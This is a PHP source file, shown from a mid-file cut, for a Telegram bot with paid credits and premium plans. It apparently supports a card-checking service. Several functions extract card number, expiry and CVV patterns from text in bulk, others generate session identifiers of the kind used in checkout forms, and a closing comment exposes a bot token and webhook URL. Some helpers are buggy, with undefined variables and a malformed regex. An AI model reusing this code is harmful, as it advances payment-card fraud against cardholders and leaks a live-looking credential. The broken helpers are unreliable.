            return false;
        }
    }

    return true;
}

function cmd($text, $tx){ 
    if(empty($text)) return false;
    $comand = explode(" ", $text);
    if(empty($comand[0]) || !isset($comand[0][0])) return false;
    if (!is_numeric($comand[0][0]) && !ctype_alpha($comand[0][0]) && substr($comand[0], 1) == $tx) return true;
    return false;
}



function seg2tiempo($segundos) {
    $tiempo = abs($segundos);
    $dias = floor($tiempo / 86400);
    $horas = gmdate('H', $tiempo);
    $minutos = gmdate('i', $tiempo);
    $segundos = gmdate('s', $tiempo);
    $formato = '';
    if ($dias > 0) {
        $formato .= $dias . 'day(s) ';
    }
    $formato .= $horas . 'h ';
    $formato .= $minutos . 'm ';
    $formato .= $segundos . 's';
    return $formato;
}






if(cmd($message, "me")){
    deleteprm($userId);
    Dcred($userId);
    if(strlen($r_userId > 0)) {
        $userId = $r_userId;
        $username = $r_username;
        $firstname = $r_firstname;

    }
    $kld = timepremi($userId);
    $userData = $kld ? $kld - time() : null;
    $kld = $userData ? seg2tiempo($userData) : 'No active plan';
    $res = Credis($userId);
    $creditos = $res['creditos'];
    $timecred = $res['Tiempo'];

    if (empty($timecred)) {
        $TimCrd = '0';
    } else {
        $Timuse = $timecred - time();
        $TimCrd = seg2tiempo($Timuse);
    }
   $Rank = getUserRank($userId, $chatId, $Mi_Id);
    $text = "<b>User:</b> <a href='tg://user?id=$userId'>$firstname</a>\n" .
            "<b>Username:</b><code> @$username</code>\n" .
            "<b>Userid:</b> [<code>$userId</code>]\n" .
            "<b>creditos:</b> <code>" . ($creditos ?: '0') . "</code>|Time : <code>$TimCrd</code>\n" .
            "<b>Rank:</b><code> $Rank</code>\n" .
            "<b>Expired in:</b> <code>$kld</code>";
            
            
            $idioma_cambiar = IdiomaUser($userId);
            if(empty($idioma_cambiar)){
                $idioma_cambiar = 'en';
                
            }
            if($idioma_cambiar == 'en'){
                $idioma_actual = 'es';
                $idioma_cambiar = 'en';
            }
            $text = traducir($text,$idioma_cambiar);
    $telegram->sendMessage([
        'chat_id' => $chatId,
        'reply_to_message_id' => $message_id,
        'text' => $text,
        'parse_mode' => 'HTML'
    ]);
        
}




function reply_to($chatId,$message_id,$keyboard,$message) {
    global $gId;
      $idioma_cambiar = IdiomaUser($gId);
            if(empty($idioma_cambiar)){
                $idioma_cambiar = 'en';
                
            }
            if($idioma_cambiar == 'en'){
                $idioma_actual = 'es';
                $idioma_cambiar = 'en';
            }
        $message = traducir($message,$idioma_cambiar);
        $url = $GLOBALS['website']."/sendMessage?chat_id=".$chatId."&text=".$message."&reply_to_message_id=".$message_id."&parse_mode=HTML&reply_markup=".$keyboard."";
        return file_get_contents($url);
}
          

function sendMessage($chatId,$keyboard,$message) {
        
        $url = $GLOBALS['website']."/sendMessage?chat_id=".$chatId."&text=".$message."&reply_to_message_id=".$message_id."&parse_mode=HTML";
        file_get_contents($url);
       
}
function sendMessage2($chatId,$keyboard,$message,$message_id) {
       
    $url = $GLOBALS['website']."/sendMessage?chat_id=".$chatId."&text=".$message."&message_id=".$message_id."&parse_mode=HTML&reply_markup=".$keyboard."";
    file_get_contents($url);
   
}
function editMessageTex($cchatid2,$keyboard,$message,$message_id2) {
        
    $url = $GLOBALS['website']."/editMessageText?chat_id=".$cchatid2."&text=".$message."&reply_to_message_id=".$message_id2."&parse_mode=HTML";
    file_get_contents($url);
   
}
function answerCallbackQuery($queryid, $text, $show) {
     
    $url = $GLOBALS['website'] . '/answerCallbackQuery?callback_query_id=' . $queryid . '&text=' . $text . '&show_alert=' . $show;
    file_get_contents($url);
}

function sendVoice ($chatId,$original) {
       
        $url = $GLOBALS['website']."/sendVoice?chat_id=".$chatId."&voice=".$original."";
        file_get_contents($url);
}
function deleteM ($chatId,$message_id) {
       
        $url = $GLOBALS['website']."/deleteMessage?chat_id=".$chatId."&message_id=".$message_id."";
        file_get_contents($url);
}
function string_between_two_string($str, $starting_word, $ending_word){
$subtring_start = strpos($str, $starting_word);
$subtring_start += strlen($starting_word);
$size = strpos($str, $ending_word, $subtring_start) - $subtring_start;
return substr($str, $subtring_start, $size);
}
function GetStr($string, $start, $end) {
    $str = explode($start, $string);
    if (count($str) < 2) {
        return "null"; 
    }
    $str = explode($end, $str[1]);
    if (count($str) < 2) {
        return "null"; 
    }
    return $str[0];
}


function g($l, $k, $p){
  return explode($p, explode($k, $l)[1])[0];
}
// function gibarray($message){
// 
// }

function capture($string, $start, $end)
{
        $str = explode($start, $string);
        $str = explode($end, $str[1]);
        $str = trim(strip_tags($str[0]));
        return $str;
}

function value($str,$find_start,$find_end)
{
     
    $start = @strpos($str,$find_start);
    if ($start === false)
    {
        return "";
    }
    $length = strlen($find_start);
    $end    = strpos(substr($str,$start +$length),$find_end);
    return trim(substr($str,$start +$length,$end));
}

function Webkit_Post_Data($string, $first, $second, $third, $fourth){
    $result = '';
    $string = urlencode($string);
    $first = urlencode($first);
    $second = urlencode($second);

    for ($i = 1; $i < substr_count($string, $first) + 1; $i++){
      $one = explode($second, explode($first, $string)[$i])[0];
      $two = urlencode(trim(preg_replace('/\s\s+/', '', explode($fourth, explode($third, urldecode($string))[$i])[0])));
      $result .= $one."=".$two.'&';
      };

      return rtrim($result, '&');
  }

function cleansix($string) {
    // Remover los caracteres no numéricos y dejar solamente 16 dígitos consecutivos
    preg_match_all("/(\d{15,16})[\/\s:|]*?(\d{1,2})[\/\s|]*?(\d{2,4})[\/\s|-]*?(\d{3,4})/", $string, $matches);
    $tarjetas = $matches[0];
    // Devolver las primeras 6 tarjetas limpias, separadas por un salto de línea
    return implode("\n", array_slice($tarjetas, 0, 30));
}

function clea_cc($string) {
    preg_match_all("/(\d{15,16})[\/\s:|]*?(\d{1,2})[\/\s|]*?(\d{2,4})[\/\s|-]*?(\d{3,4})/", $string, $matches);
    $tarjetas = $matches[0];
    $tarjetas = str_replace(" ", "", $tarjetas); 
    return implode("\n", array_slice($tarjetas, 0, 1));
}

function cleanon($string) {
    preg_match_all("/(\d{15,16})[\/\s:|]*?(\d{1,2})[\/\s|]*?(\d{2,4})[\/\s|-]*?(\d{3,4})/", $string, $matches);
    $tarjetas = $matches[0];
    $tarjetas = str_replace(" ", "", $tarjetas); 
    return implode("\n", array_slice($tarjetas, 0, 1));
}

function clean($string) {
    preg_match_all("/(\d{15,16})[\/\s:|]*?(\d{1,2})[\/\s|]*?(\d{2,4})[\/\s|-]*?(\d{3,4})/", $string, $matches);
    $tarjetas = $matches[0];
    $tarjetas = str_replace(" ", "", $tarjetas); 
    return implode("\n", array_slice($tarjetas, 0, 1));
}
function clean5($string) {
     
$text = preg_replace("/\r|\n/", " ", $string);
$str1 = preg_replace('/\s+/', ' ', $text);
$str = preg_replace("/[^0-9x]/", " ", $str1);
$string = trim($str, " ");
$lista = preg_replace('/\s+/', ' ', $string);
         return $lista; 
        }

function clean2($string) {
  $text = preg_replace("/\r|\n/", " ", $string);
     $str1 = preg_replace('/\s+/', ' ', $text); 
$string = trim($str1, " ");
$lista = preg_replace('/\s+/', ' ', $string);
// 
   return $lista; 
}
function clean1($string) {
$str = preg_replace("/[^0-9]/| ![ \x]*//.*[ \x]*!", " ", $string);
   return $str; 
}

function cleean($string) {
$input = preg_replace("/\W/", " ", $string);
$input = preg_replace("/\r|\n/", ' ', $input);
$input = preg_replace("/[^0-9]/", ' ', $input);
$input = preg_replace('/\s+/', ' ', $input);
$input = trim($input, ' ');
return $input; 
}


function RemoveSpecialChar($str) { 
    $res = str_replace(array( '\'', '"', 
    ',' , ';', '<', '>','.' ), '', $str); 
    return $res; 
} 

function GUID(){
if (function_exists('com_create_guid') === true){
return trim(com_create_guid(), '{}');
}
return sprintf('%04X%04X-%04X-%04X-%04X-%04X%04X%04X%04X%04X', mt_rand(0, 65535), mt_rand(0, 65535), mt_rand(0, 65535), mt_rand(16384, 20479), mt_rand(32768, 49151), mt_rand(0, 65535), mt_rand(0, 65535), mt_rand(0, 65535), mt_rand(0, 65535), mt_rand(0, 65535));
}
function MUID(){
if (function_exists('com_create_muid') === true){
return trim(com_create_muid(), '{}');
}
return sprintf('%04X%04X-%04X-%04X-%04X-%04X%04X%04X%04X%04X', mt_rand(0, 65535), mt_rand(0, 65535), mt_rand(0, 65535), mt_rand(16384, 20479), mt_rand(32768, 49151), mt_rand(0, 65535), mt_rand(0, 65535), mt_rand(0, 65535), mt_rand(0, 65535), mt_rand(0, 65535));
}

function SID(){
if (function_exists('com_create_sid') === true){
return trim(com_create_sid(), '{}');
}
return sprintf('%04X%04X-%04X-%04X-%04X-%04X%04X%04X%04X%04X', mt_rand(0, 65535), mt_rand(0, 65535), mt_rand(0, 65535), mt_rand(16384, 20479), mt_rand(32768, 49151), mt_rand(0, 65535), mt_rand(0, 65535), mt_rand(0, 65535), mt_rand(0, 65535), mt_rand(0, 65535));
}
// sendMessage($chatId,$keyboard,$rand);
function edit_message($chatId,$message_id,$keyboard,$message) {
   $url = $GLOBALS['website']."/editMessageText?chat_id=".$chatId."&text=".$message."&message_id=".$message_id."&parse_mode=HTML";
        file_get_contents($url);
}
function editMessage ($chatId, $message,$message_id,$keywords){
global $botToken;
$url = "https://api.telegram.org/bot".$botToken."/editMessageText?chat_id=$chatId&text=$message&message_id=$message_id&parse_mode=HTML&reply_markup=$keywords";
$result = file_get_contents($url);      
}
function botoned ($cchatid2, $message,$cmessage_id2,$keywords){
    global $botToken;
    $url = "https://api.telegram.org/bot".$botToken."/editMessageText?chat_id=$cchaid2&text=$message&message_id=$cmessage_id2&parse_mode=HTML&reply_markup=$keywords";
    $result = file_get_contents($url);      
    }
function multiexplode($delimiters, $string){
$one = str_replace($delimiters, $delimiters[0], $string);
$two = explode($delimiters[0], $one);
return $two;
}


function inStr($string, $start, $end, $value) {
    $str = explode($start, $string);
    $str = explode($end, $str[$value]);
    return $str[0];
}
function mod($dividendo,$divisor) {     return round($dividendo - (floor($dividendo/$divisor)*$divisor));
 }

function gibarray($message){
    // $cuted = substr($message, 6);
    return explode("\n", $message);
}



// ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------//



//https://api.telegram.org/bot5456276655:AAFt3u9hGVZxA72kBJrTc9W-Bmp7CWjLJBA/setWebhook?url=https://c4d6-2600-1f13-415-1900-1189-4117-dea7-601a.ngrok.io/index.php

?>   